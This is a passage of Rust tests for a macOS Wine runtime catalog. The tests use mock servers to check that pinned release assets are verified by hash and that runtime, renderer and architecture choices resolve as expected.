        assert!(rel.sha256.is_some_and(|d| d.starts_with("203f9e9f")));
    }

    #[tokio::test]
    async fn replaced_upstream_asset_is_refused() {
        let server = wiremock::MockServer::start().await;
        mock_engines(&server, Some("sha256:00ff")).await;
        let http = http_client().unwrap();
        let err = probe(find("winecx").unwrap(), None, &http, &server.uri())
            .await
            .unwrap_err();
        assert!(matches!(err, MacAppError::CatalogUnreachable { .. }));
        assert!(err.to_string().contains("differs from the pinned"), "{err}");
    }

    /// The contents API answer for `src/winetricks` at the pinned tag.
    async fn mock_winetricks_file(server: &wiremock::MockServer, blob: &str) {
        wiremock::Mock::given(wiremock::matchers::method("GET"))
            .and(wiremock::matchers::path(
                "/repos/Winetricks/winetricks/contents/src/winetricks",
            ))
            .and(wiremock::matchers::query_param("ref", "20260125"))
            .respond_with(
                wiremock::ResponseTemplate::new(200).set_body_json(serde_json::json!({
                    "type": "file", "name": "winetricks", "path": "src/winetricks",
                    "sha": blob, "size": 830687,
                    "download_url": "https://raw.githubusercontent.com/Winetricks/\
                                     winetricks/20260125/src/winetricks",
                })),
            )
            .mount(server)
            .await;
    }

    /// #106: winetricks releases carry only a signature since 20220411, so
    /// the catalog pins the script at the latest tag instead of taking the
    /// newest release with a tarball (20210206).
    #[tokio::test]
    async fn pinned_file_probes_the_tag_and_carries_the_pin() {
        let server = wiremock::MockServer::start().await;
        let entry = find("winetricks").unwrap();
        let Some(Discovery::PinnedFile(pin)) = &entry.discovery else {
            panic!("winetricks is a pinned file");
        };
        assert_eq!((pin.tag, pin.path), ("20260125", "src/winetricks"));
        mock_winetricks_file(&server, pin.git_sha).await;
        let http = http_client().unwrap();
        let rel = probe(entry, None, &http, &server.uri()).await.unwrap();
        assert_eq!(rel.tag, "20260125");
        assert_eq!(rel.asset_name, "winetricks");
        assert!(rel.asset_url.ends_with("/20260125/src/winetricks"));
        assert_eq!(rel.size, 830687);
        assert_eq!(rel.sha256.as_deref(), Some(pin.sha256));
        assert_eq!(
            probe(entry, Some("20260125"), &http, &server.uri())
                .await
                .unwrap(),
            rel
        );
        let err = probe(entry, Some("20210206"), &http, &server.uri())
            .await
            .unwrap_err();
        assert!(err.to_string().contains("pinned to 20260125"), "{err}");
    }

    #[tokio::test]
    async fn moved_tag_is_refused_and_a_missing_file_unreachable() {
        let server = wiremock::MockServer::start().await;
        mock_winetricks_file(&server, "00ff").await;
        let http = http_client().unwrap();
        let entry = find("winetricks").unwrap();
        let err = probe(entry, None, &http, &server.uri()).await.unwrap_err();
        assert!(matches!(err, MacAppError::CatalogUnreachable { .. }));
        assert!(err.to_string().contains("tag was moved"), "{err}");

        let empty = wiremock::MockServer::start().await;
        let err = probe(entry, None, &http, &empty.uri()).await.unwrap_err();
        assert!(err.to_string().contains("no longer available"), "{err}");
    }

    /// #1188: a pinned asset that upstream deleted, alone or with its release.
    #[tokio::test]
    async fn a_deleted_pinned_asset_is_said_to_be_gone() {
        let http = http_client().unwrap();
        let entry = find("d3dmetal").unwrap();
        let release = serde_json::json!({
            "tag_name": "v1.0", "prerelease": false, "published_at": "",
            "assets": [{"name": "Template-9.tar.xz", "size": 1,
                        "browser_download_url": "http://x/9"}],
        });
        for answer in [
            wiremock::ResponseTemplate::new(200).set_body_json(release),
            wiremock::ResponseTemplate::new(404),
            wiremock::ResponseTemplate::new(410),
        ] {
            let server = wiremock::MockServer::start().await;
            wiremock::Mock::given(wiremock::matchers::path(
                "/repos/Sikarugir-App/Template/releases/tags/v1.0",
            ))
            .respond_with(answer)
            .mount(&server)
            .await;
            let err = probe(entry, None, &http, &server.uri()).await.unwrap_err();
            let err = err.to_string();
            let said = format!("({}) is no longer available upstream", TEMPLATE.asset);
            assert!(err.contains(&said), "{err}");
        }
    }

    #[test]
    fn crossover_lineage_comes_from_the_catalog() {
        assert_eq!(crossover_build("winecx"), Some("Sikarugir-App/Engines"));
        assert_eq!(
            crossover_build("winecx26"),
            Some("gauthierpiarrette/highball-engine")
        );
        assert_eq!(crossover_build("wine-stable"), None);
        assert_eq!(crossover_build("nope"), None);
    }

    #[test]
    fn entries_and_statuses() {
        assert!(find("wine-staging").is_some());
        assert!(find("nope").is_none());
        assert_eq!(entries().len(), 14);
        // The default track is the pinned CX 26.3 engine with its Frameworks
        // set (docs/20 §3.4), listed first; CX24 stays as the rollback.
        let cx = find(DEFAULT_RUNTIME).unwrap();
        assert_eq!(cx.id, "winecx26");
        assert_eq!(entries()[0].id, DEFAULT_RUNTIME);
        assert!(matches!(cx.status, Status::Available));
        assert!(matches!(cx.discovery, Some(Discovery::Pinned(_))));
        let fw = cx.frameworks.as_ref().unwrap();
        assert_eq!(fw.dir, "Template-1.0.31.app/Contents/Frameworks");
        for lib in ["libfreetype", "libinotify", "libgnutls", "libMoltenVK"] {
            assert!(fw.notices.iter().any(|(p, _)| *p == lib), "{lib}");
        }
        assert!(
            entries()
                .iter()
                .filter(|e| !CX_LINEAGE.contains(&e.id))
                .all(|e| e.frameworks.is_none())
        );
        assert_eq!(
            cx.discovery.as_ref().unwrap().pinned_version(),
            Some("26.3-20261014")
        );
        assert!(cx.needs_rosetta() && !cx.vendor_signed);
        // The CX24 rollback keeps the same Frameworks set.
        let cx24 = find("winecx").unwrap();
        assert!(matches!(cx24.status, Status::Available));
        assert_eq!(cx24.frameworks.as_ref().unwrap().dir, fw.dir);
        // Renderers (#70): pinned, game-dir vs engine overlay.
        assert!(matches!(
            find("cnc-ddraw").unwrap().kind,
            Kind::Renderer {
                payload: "ddraw.dll",
                overlay: false,
                subdir: None,
                ..
            }
        ));
        let dxmt = find("dxmt").unwrap();
        assert!(matches!(
            dxmt.kind,
            Kind::Renderer {
                payload: "winemetal.so",
                overlay: true,
                subdir: None,
                ..
            }
        ));
        assert!(dxmt.license.starts_with("LGPL-2.1"));
        // D3DMetal (#71): consent-gated, the Template's kit, Apple's notice,
        // the same pinned asset as winecx's Frameworks set.
        let d3dm = find("d3dmetal").unwrap();
        assert!(matches!(d3dm.status, Status::ConsentRequired));
        assert!(!d3dm.redistributable);
        let Kind::Renderer {
            overlay: true,
            subdir: Some(sub),
            notice: Some(notice),
            ..
        } = d3dm.kind
        else {
            panic!("d3dmetal is an overlay renderer with a subdir and a notice");
        };
        assert!(sub.ends_with("/renderer/d3dmetal"));
        assert!(notice.contains("Apple Inc.") && notice.contains("non-commercial"));
        let (Some(Discovery::Pinned(pin)), Some(fw)) = (&d3dm.discovery, &cx.frameworks) else {
            panic!("pinned");
        };
        assert_eq!((pin.asset, pin.sha256), (fw.asset.asset, fw.asset.sha256));
        assert!(sub.starts_with(fw.dir.trim_end_matches("/Frameworks")));
        for id in ["cnc-ddraw", "dxmt", "d3dmetal"] {
            assert!(
                matches!(find(id).unwrap().discovery, Some(Discovery::Pinned(_))),
                "{id}"
            );
        }
        assert!(matches!(
            find("wine-crossover").unwrap().status,
            Status::Gone { .. }
        ));
        assert!(!find("gptk").unwrap().redistributable);
        assert!(find("wine-staging").unwrap().redistributable);
    }

    #[test]
    fn every_entry_is_x86_64_under_rosetta_and_only_gptk_is_kept_as_shipped() {
        for e in entries() {
            match e.id {
                "winetricks" => assert_eq!((e.arch, e.needs_rosetta()), (None, false)),
                UMU | COMET | GE_PROTON => assert_eq!(e.arch, Some(Arch::X86_64), "{}", e.id),
                _ => assert_eq!(e.arch, Some(Arch::X86_64Rosetta), "{}", e.id),
            }
            assert_eq!(e.vendor_signed, e.id == "gptk", "{}", e.id);
        }
        assert_eq!(find("dxmt").unwrap().arch.unwrap().dir(), "x86_64");
    }

    #[test]
    fn runtime_resolution_per_host_arch() {
        use Arch::*;
        let intel = HostArch::Intel;
        let rosetta = HostArch::AppleSilicon { rosetta: true };
        let bare = HostArch::AppleSilicon { rosetta: false };
        // Today's runtimes: anywhere but an Apple Silicon Mac without Rosetta.
        assert!(runs_on(X86_64Rosetta, intel).is_ok());
        assert!(runs_on(X86_64Rosetta, rosetta).is_ok());
        let err = runs_on(X86_64Rosetta, bare).unwrap_err();
        assert!(err.starts_with("Rosetta-only runtime on a Mac without Rosetta"));
        // An ARM64 runtime (post-Rosetta): Apple Silicon only, Rosetta or not.
        assert!(runs_on(Arm64, rosetta).is_ok());
        assert!(runs_on(Arm64, bare).is_ok());
        assert!(runs_on(Arm64, intel).unwrap_err().contains("Intel Mac"));

        // Refs: catalog ids (derived versions too); host Wines are x86_64.
        assert_eq!(runtime_arch("winecx/24.0.7_7+dxmt-v0.80"), X86_64Rosetta);
        assert_eq!(runtime_arch("gptk"), X86_64Rosetta);
        assert_eq!(runtime_arch("path:/opt/wine"), X86_64Rosetta);
        assert_eq!(runtime_arch("no-such/1"), X86_64Rosetta);
    }

    #[test]
    fn mismatched_runtime_and_renderer_arch_is_refused() {
        use Arch::*;
        let dxmt = find("dxmt").unwrap();
        assert!(check_renderer_arch(X86_64Rosetta, dxmt).is_ok());
        let err = check_renderer_arch(Arm64, dxmt).unwrap_err();
        assert!(
            err.contains("dxmt is built for x86_64, the runtime is arm64"),
            "{err}"
        );
        assert!(Arm64ec.renders_for(Arm64) && Arm64.renders_for(Arm64));
        assert!(!Arm64ec.renders_for(X86_64Rosetta));
    }

    #[test]
    fn wine_recommendation_table() {
        // Design 12 §7 — every row of the mapping, as data. The default
        // track is winecx26 (docs/20 §3.4).
        let default_plain = WineRecommendation {
            id: "winecx26",
            notice: None,
        };
        assert_eq!(recommend_for_wine(None), default_plain);
        assert_eq!(recommend_for_wine(Some("")), default_plain);
        assert_eq!(recommend_for_wine(Some("  ")), default_plain);
        assert_eq!(recommend_for_wine(Some("system")), default_plain);
        // Exact mac-servable ids pass through untouched.
        assert_eq!(recommend_for_wine(Some("winecx26")), default_plain);
        for id in ["winecx", "wine-staging", "wine-stable"] {
            assert_eq!(
                recommend_for_wine(Some(id)),
                WineRecommendation { id, notice: None }
            );
        }
        // Linux runner pins → the default + notice.
        for v in ["lutris-7.2-2", "GE-Proton9-20", "ge-8-26"] {
            let r = recommend_for_wine(Some(v));
            assert_eq!(r.id, "winecx26", "{v}");
            assert!(r.notice.is_some(), "{v}");
        }
        // Crossover pins → the CX track, no notice.
        assert_eq!(
            recommend_for_wine(Some("wine-crossover-22.1.1")),
            default_plain
        );
        // gptk is never a recipe side effect (D9 consent lane).
        let r = recommend_for_wine(Some("gptk"));
        assert_eq!(r.id, "winecx26");
        assert!(r.notice.is_some());
        // Unknown ids → the Linux fallback (default + notice).
        let r = recommend_for_wine(Some("some-future-runner-1.0"));
        assert_eq!(r.id, "winecx26");
        assert!(r.notice.is_some());
    }
}
